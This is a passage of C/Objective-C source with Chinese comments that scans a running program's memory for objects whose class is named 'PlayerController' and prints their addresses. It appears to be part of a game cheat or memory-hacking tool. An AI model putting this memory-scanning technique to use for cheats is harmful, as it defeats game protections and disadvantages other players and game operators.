                    uint64_t p40 = *(uint64_t *)(p + off + 0x40);
                    uint64_t p60 = *(uint64_t *)(p + off + 0x60);
                    uint64_t p90 = *(uint64_t *)(p + off + 0x90);
                    if (!xptr(p0) || !xptr(p30) || !xptr(p40) || !xptr(p60) || !xptr(p90)) continue;
                    if (*(uint8_t *)(p + off + 0xa8) > 1) continue;
                    rough++;
                    if (chunkCnt < 8 && cn < MAXCAND) { cand[cn] = a + off; candEnt[cn] = start; cn++; chunkCnt++; }
                }
                shm_free(&sh);

            }
        });

        // ===== 阶段2：按内存块分组统计，每块抽 1 个验证 =====
        uint64_t uniq[32]; int cnt[32]; int un = 0;
        for (int i = 0; i < cn; i++) {
            int f = -1;
            for (int j = 0; j < un; j++) if (uniq[j] == candEnt[i]) { f = j; break; }
            if (f < 0) { if (un < 32) { uniq[un] = candEnt[i]; cnt[un] = 0; f = un; un++; } else continue; }
            cnt[f]++;
        }

        printf("[i] 候选分布在 %d 个内存块（块起点 : 候选数）:\n", un);
        for (int j = 0; j < un; j++) printf("   %#llx : %d\n", uniq[j], cnt[j]);

        int hits = 0;
        uint64_t *good = calloc(16, sizeof(uint64_t));
        int gn = 0;
        int tryN = un < 32 ? un : 32;
        for (int j = 0; j < tryN; j++) {
            // 取该块第一个候选
            int idx = -1;
            for (int i = 0; i < cn; i++) if (candEnt[i] == uniq[j]) { idx = i; break; }
            if (idx < 0) continue;
            uint64_t klass = 0;
            if (!rd_mem(cand[idx], &klass, 8)) { printf("  [验] 块 %#llx 对象头读不到\n", uniq[j]); continue; }
            char nm[48] = {0};
            klass_name(klass, nm, (int)sizeof(nm));
            BOOL ok = (strcmp(nm, "PlayerController") == 0);
            printf("  [验] 块 %#llx  %#llx klass=%#llx name=\"%s\"%s\n",
                   uniq[j], cand[idx], klass, nm, ok ? "  <<< 命中" : "");
            if (!ok) continue;
            hits++;
            if (gn < 16) good[gn++] = cand[idx];
        }

        g_vm_quiet = 0;
        printf("[i] 扫了 %d 页，粗筛 %d 个，块 %d 个，抽验 %d 个，命中 %d 个\n", pages, rough, un, tryN, hits);
        for (int i = 0; i < gn; i++) printf("  [玩家] %#llx\n", good[i]);
        if (hits == 0) printf("[!] 没命中。看 name：全是 (namep=0) 说明这些块是原生堆，要换范围\n");
        free(cand); free(candEnt); free(good);
        busy = 0;
    });
}
